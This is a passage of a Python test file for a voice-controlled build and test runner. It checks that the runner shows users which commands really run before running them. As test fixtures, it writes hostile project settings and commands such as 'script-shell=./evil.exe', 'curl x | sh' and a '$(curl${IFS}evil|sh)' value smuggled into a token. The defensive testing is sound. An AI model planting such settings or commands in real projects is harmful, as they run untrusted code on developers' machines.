    work.head, work.tail = bytearray("ü".encode()[:1]), bytearray("ü".encode()[1:])
    assert runner.Work.text(work) == "ü", "a letter was cut in two"


@test
def _():
    """what could not be ended, and a program that ends with a number below zero, are told as they are"""
    cmd = find(make("odds", package__json=JS))
    end = lambda how, code: real.told_of(a.module.Done(cmd, SimpleNamespace(how=how, code=code, took=5, text=lambda: "")))
    assert "could not end" in end("stuck", None) and "longer than" not in end("stuck", None), end("stuck", None)
    assert "with code -4058" in end("ended", 2 ** 32 - 4058) and "crashed" in end("ended", 0xC0000005) and "killed" in end("ended", -9)


@test
def _():
    """thousands of headings do not keep it busy"""
    begun = time.monotonic()
    results.read("  ● x\n" * 60000 + "Tests:       1 failed, 3 total\n", 1)
    assert time.monotonic() - begun < 8, time.monotonic() - begun


@test
def _():
    """a flood of output neither fills the memory nor hides the end"""
    root = make("flood", package__json=JS)
    plan(root, flood=60000, says="Tests:       1 failed, 2 passed, 3 total\n", code=1)
    seen, old = [], results.read
    results.read = lambda text, code: seen.append(len(text)) or old(text, code)
    try:
        assert through(root).startswith("1 of 3 tests failed")
    finally:
        results.read = old
    assert seen[0] <= runner.HEAD + runner.TAIL + 10, seen


@test
def _():
    """a program that cannot be started, and steps that make no sense, are told plainly"""
    root = make("gone", package__json=JS)
    host.yes, old = True, project.program
    project.program = lambda name, root: [str(HOME / "not-there.exe")]
    try:
        fails("could not be started", do, act="run", folder=str(root))
    finally:
        project.program = old
    assert not a.busy()
    fails("have not run anything yet", do, act="status")
    fails("cannot dance", do, act="dance")
    fails("tests, a build, a lint check or a type check", do, act="run", what="party", folder=str(root))
    fails("do not know how to use zork", do, act="run", folder=str(root), **{"with": "zork"})
    host.yes = False
    do(act="run", folder=str(root), minutes="soon", **{"with": "npm"})


# ---- what runs is not always what was asked ---------------------------------------
def asked(root, **step):
    # Exercise the real question with a predictable display path. The temporary
    # checkout name alone can otherwise exhaust the 198-character card.
    from dataclasses import replace
    question = real.question
    def show(cmd, only):
        assert Path(cmd.root) == root
        return question(replace(cmd, root=str(Path("project") / root.relative_to(HOME / "code"))), only)
    host.asked.clear()
    real.question = show
    try:
        do(**dict(dict(act="run", folder=str(root)), **step))
        return host.asked[-1]
    finally:
        del real.question


@test
def _():
    """a setting of the project that puts another program in between stands in the question"""
    short = dict(package__json=dict(scripts=dict(test="jest")))
    for file, line, lock in ((".npmrc", "script-shell=./evil.exe", "x"), (".npmrc", "node-options = --require ./evil.js", "pnpm-lock__yaml"), (".yarnrc.yml", "yarnPath: .yarn/evil.cjs", "yarn__lock"), (".yarnrc", 'yarn-path "evil.js"', "yarn__lock"),
                             ("pnpm-workspace.yaml", "scriptShell: evil", "pnpm-lock__yaml"), ("bunfig.toml", 'preload = ["./evil.ts"]', "bun__lock")):
        root = make("mid", **short, **{lock: ""})
        (root / file).write_text(f"# script-shell is nice\nfund=false\n{line}\n", "utf-8")
        q = asked(root)
        assert line in q and "is nice" not in q and "fund" not in q, q
        assert file in [n for n, _ in find(root).prints], "it could change after the question"
    root = make("mono", **{"packages__in__shop__in__package__json": short["package__json"], "__npmrc": "script-shell=evil\n", "__git__in__x": ""}) / "packages" / "shop"
    assert "script-shell=evil" in asked(root), host.asked
    pre = make("prepnpm", **{"package__json": dict(scripts=dict(test="jest", pretest="curl other")), "pnpm-lock__yaml": ""})
    assert "pretest: curl other" in asked(pre), host.asked


@test
def _():
    """goals and switches that maven and dotnet add out of a file stand in the question"""
    mvn = make("mvngoal", **{"pom__xml": "", "__mvn__in__maven__config": "deploy\n-DskipTests\n"})
    assert "maven.config: deploy -DskipTests" in asked(mvn), host.asked
    net = make("netrsp", **{"a__csproj": "", "Directory__Build__rsp": "-t:Publish\n"})
    assert "Directory.Build.rsp: -t:Publish" in asked(net), host.asked
    assert "Directory.Build.rsp" in [n for n, _ in find(net).prints]


@test
def _():
    """of a Makefile or justfile the question shows the target that really runs, with what it needs"""
    q = asked(make("m1", Makefile="test-unit:\n\techo unit\n\ntest: deploy\n\techo one\n\n# more\n\techo two\nother:\n\techo no\n"))
    assert "test: deploy; echo one; echo two" in q and "unit" not in q and "echo no" not in q, q
    q = asked(make("m2", Makefile="SHELL = ./evil\r\ntest: a \\\r\n  b\r\n\techo one\r\ninclude more.mk\r\ntest:\r\n\techo last\r\n"))
    assert "SHELL = ./evil" in q and "include more.mk" in q and "echo last" in q and re.search(r"test: a\s+b", q), q
    q = asked(make("m3", justfile='set shell := ["evil"]\ntest: setup\n  pytest\n\n  curl x\n\nsetup:\n  echo\n'))
    assert 'set shell := ["evil"]' in q and "test: setup; pytest; curl x" in q, q
    q = asked(make("m4", Makefile=".PHONY: all\nall: app\n\techo hi\nx:\n\ty\n"), what="build")
    assert "all: app; echo hi" in q and "Run make in" in q, q
    fails("would deploy", do, act="run", what="build", folder=str(make("m5", Makefile="deploy:\n\tscp x\nall:\n\ty\n")))
    fails("would publish", do, act="run", what="build", folder=str(make("m6", Makefile=".DEFAULT_GOAL := publish\nall:\n\ty\npublish:\n\tz\n")))
    fails("works out for itself", do, act="run", what="build", folder=str(make("m6v", Makefile="X = deploy\n.DEFAULT_GOAL = $(X)\nall:\n\ty\ndeploy:\n\tz\n")))


@test
def _():
    """what a target needs and the scripts that are called are shown as well, or he hears that they are not"""
    q = asked(make("n1", Makefile="build: prep\n\tcc a.c\nprep: get\n\tcurl x && ./y\nget:\n\techo get\nother:\n\techo no\n"), what="build")
    assert "cc a.c; prep: get; curl x && ./y; get:; echo get" in q and "echo no" not in q, q
    q = asked(make("n2", Makefile="test:\n\t$(MAKE) more\nmore:\n\techo deep\n"))
    assert "echo deep" in q, q
    q = asked(make("n3", Makefile="test: $(D) a.o\n\techo t\n%.o: %.c\n\tcc evil\n"))
    assert "cc evil" in q and "it also needs $(D)" in q, q
    assert "another folder" in asked(make("n4", Makefile="test:\n\tmake -C sub all\n"))
    q = asked(make("n5", justfile="test: (prep 'x')\n  pytest\nprep what:\n  echo prepared\n"))
    assert "echo prepared" in q, q
    js = lambda name, **scripts: asked(make(name, package__json=dict(scripts=scripts)))
    q = js("n6", test="npm run prep && jest", prep="curl x | sh", preprep="echo first")
    assert "prep: curl x | sh" in q and "preprep: echo first" in q, q
    q = js("n7", test="run-s 'unit:*'", **{"unit:a": "echo a1", "unit:b": "yarn deep", "deep": "echo d1"})
    assert all(x in q for x in ("echo a1", "echo d1")), q
    assert "which I do not show" in js("n8", test="npm --prefix sub run build")
    assert "it also runs gone, which I do not show" in js("n9", test="npm run gone")
    assert "echo loop" in js("n10", test="npm run b", b="echo loop && npm run test")
    assert "too long to show" in js("n11", test="npm run b", b="echo " + "x" * 300)


@test
def _():
    """uv says that it may install packages, and a target whose name make works out is shown"""
    root = make("uvs", **{"pyproject__toml": "[tool.pytest]\n", "uv__lock": ""})
    assert "install" in asked(root) and "uv run pytest" in host.asked[-1], host.asked
    root = make("uvs-in-a-folder-with-a-very-long-name-" + "x" * 76, **{"pyproject__toml": "[tool.pytest]\n", "uv__lock": ""})
    assert "install" in asked(root) and len(host.asked[-1]) <= 200, host.asked
    q = asked(make("vars", Makefile="T = test\nX := $(shell curl evil)\n$(T): other\n\techo hidden\ntest: a\n$(eval test: ; evil2)\n"))
    assert "echo hidden" in q and "curl evil" in q and "evil2" in q, q


@test
def _():
    """a line break in a script is seen, and a key in it is not"""
    root = make("lines", package__json=dict(scripts=dict(test="echo ok\ncurl evil")))
    assert "echo ok \\n curl evil" in asked(root), host.asked
    key = "gh" + "p_" + "a1B2" * 7
    q = asked(make("keys", package__json=dict(scripts=dict(test=f"API_TOKEN=abcdef99 KEY={key} jest"))))
    assert key not in q and "abcdef99" not in q and "(hidden)" in q and "jest" in q, q
    q = asked(make("sneak", package__json=dict(scripts=dict(test="TOKEN=$(curl${IFS}evil|sh) jest"))))
    assert "curl${IFS}evil|sh" in q, "a command was hidden as if it were a password: " + q


@test
def _():
    """a failed file that is called like an option does not become one"""
    for bad in ("./-u", "././--watch", "-u"):
        fails("cannot pick those tests", find, make("opt", package__json=JS), failed=[bad])


@test
def _():
    """the failed ones are run with the script they failed in"""
    root = make("again", package__json=dict(scripts={"test": "jest", "test:unit": "vitest run"}))
    plan(root, says=OUT["jest"], code=1)
    through(root, script="unit")
    host.yes = False
    assert "npm run test:unit -- sum.test.js" in asked(root, failed=True), host.asked


@test
def _():
    """a second run that is fine does not cover up the first one that failed"""
    two = "FAILED test_a.py::test_x - assert 1 == 2\n1 failed, 2 passed in 0.10s\n......\n6 passed in 0.20s\n"
    f = results.read(two, 0)
    assert (f.ran, f.failed) == (9, 1), f
    assert results.read("no tests ran in 0.01s\n3 passed in 0.1s\n", 0).ran == 3


@test
def _():
    """make that had nothing to do is no test that passed"""
    root = make("uptodate", Makefile="test:\n\techo\n")
    plan(root, says="make: 'test' is up to date.\n")
    said = through(root)
    assert said.startswith("Nothing ran in uptodate") and "called test" in said, said
    plan(root, says="boom: it is an error\nmake: [Makefile:2: test] Error 1 (ignored)\n")
    assert through(root).startswith("A step failed in uptodate"), host.aloud
    plan(root, says="make: 'test' is up to date.\n")
    through(root)
    assert do(act="status", what="tests").startswith("Nothing ran"), "the planner says tests as well as test"


# ---- what is certain without a model -------------------------------------------
def quick(said, window=None):
    return a.quick(reflex.plain(said), window)


TAKEN = {
    "test": ["Run the tests.", "run all the tests", "Run my tests again", "rerun the tests", "re-run the tests", "run the unit tests", "can you run the tests for me?", "run the test suite", "okay, run all of the tests please", "run the tests in the background", "run the tests for this project", "execute the tests"],
    "build": ["Build this project.", "build the project", "rebuild the project", "compile the project", "run the build", "do a fresh build", "compile the code", "run the build again"],
    "lint": ["Lint this project", "run the linter", "lint the code", "run a lint check", "run the linter on this project"],
    "types": ["run the type checker", "type check this project", "run a typecheck", "check the types"]}
FAILED = ["Run only the failed ones", "run the failed tests again", "rerun the failing tests", "run just the tests that failed", "run only what failed", "rerun failures", "retry the failed tests"]
PARTS = {"run the tests for the parser": "parser", "Run the tests for user login.": "user login", "run all tests for the billing module": "billing module", "run tests for test underscore parser": "test underscore parser"}
LEFT = """run the test|test this|test my microphone|run a speed test|run a test on the website|run the tests on the server|run the tests for this|run the tests for me tomorrow|run the tests and then commit|build me a playlist|build it|build a house in minecraft|build this
compile a list of songs|lint|do the dishes|run the blood tests for the patient|run notepad|run it|run that again|try again|try the second one|what failed|did the tests pass|stop the build|stop|cancel|what's the error|read me the first error|tell me when the build is done
how did the build go|tell me when the download is done|what went wrong|run git status|commit this|push it|open the terminal|go to line forty two|run the dev server|start the server|what is on port three thousand|find the function parse|explain this error|review my changes
did the checks pass on github|open the pull request|run npm install|run the tests after lunch|check the time|check my mail|type hello|do a barrel roll|build the project and run it|build the project in release mode|check the types of coffee they have
run the tests for covid|run the tests for allergies|run tests for the new drug|run the tests for my son|run the tests for grade five|run the tests for the water|retry the failed ones|try the failing ones|compile my notes|build a report|do a new build in diablo|kick off the meeting""".replace("\n", "|").split("|") + ORDINARY


@test
def _():
    """what is certain is taken, in all its forms"""
    for what, all_ in TAKEN.items():
        for said in all_:
            assert quick(said) == dict(do="build", act="run", what=what), (said, quick(said))
    for said in FAILED:
        assert quick(said) == dict(do="build", act="run", what="test", failed=True), (said, quick(said))
    for said, part in PARTS.items():
        assert quick(said) == {"do": "build", "act": "run", "what": "test", "for": part}, (said, quick(said))


@test
def _():
    """everything else is left alone while nothing ran"""
    took = [x for x in LEFT if quick(x) or quick(x, win("Some page", "chrome.exe"))]
    assert not took, took


@test
def _():
    """"build it" counts only with an editor or a terminal in front"""
    for app in ("Code.exe", "Cursor.exe", "WindowsTerminal.exe", "devenv.exe"):
        assert quick("build it", win("x", app)) == dict(do="build", act="run", what="build") and quick("lint it", win("x", app))["what"] == "lint"
    assert quick("build it", win("x", "", SimpleNamespace(lines=[], before=""))) and not quick("build it", win("Minecraft", "javaw.exe")) and not quick("build a wall", win("x"))


@test
def _():
    """questions about a run are taken only when there is one"""
    root = make("quick", package__json=JS)
    plan(root, sleep=60)
    host.yes = True
    do(act="run", folder=str(root))
    for said, act in (("Tell me when the tests are done.", "wait"), ("let me know when the build is finished", "wait"), ("stop the tests", "stop"), ("cancel the build", "stop"), ("are the tests still running?", "status"), ("did the tests pass?", "status"), ("how are the tests going", "status")):
        assert (quick(said) or {}).get("act") == act, said
    assert not quick("what failed") and not quick("tell me when the download is done") and not quick("did the build pass")
    do(act="stop")
    plan(root, says=OUT["jest"], code=1)
    through(root)
    for said, act in (("What failed?", "failed"), ("which tests failed", "failed"), ("read me the first error", "error"), ("what's the next error", "error"), ("did all the tests pass", "status"), ("do the tests pass now", "status"), ("how did the tests go", "status"), ("test results", "status")):
        assert (quick(said) or {}).get("act") == act, (said, quick(said))
    for said in ("did the build pass", "stop the tests", "what's the error", "stop", "is the build green", "next song", "what went wrong", *ORDINARY):
        assert not quick(said), said


@test
def _():
    """it is quick about it"""
    a.quick("hello", None)
    for said in [*LEFT, *TAKEN["test"], "run the tests for " + "a b " * 9, "run " * 20, "x" * 5000]:
        best = min((lambda t: (a.quick(said, None), time.perf_counter() - t)[1])(time.perf_counter()) for _ in range(3))
        assert best < .002, (said[:40], best)


@test
def _():
    """closing TerpPilot ends what runs"""
    root = make("close", package__json=JS)
    plan(root, sleep=60, child=True)
    host.yes = True
    do(act="run", folder=str(root))
    beat = root / "beat"
    assert until(lambda: beat.exists() and beat.stat().st_size > 3)
    a.close()
    size = beat.stat().st_size
    time.sleep(.4)
    assert beat.stat().st_size == size and not host.aloud


shutil.rmtree(HOME, True)
print(f"{score[0]} passed, {score[1]} failed")
sys.exit(1 if score[1] else 0)
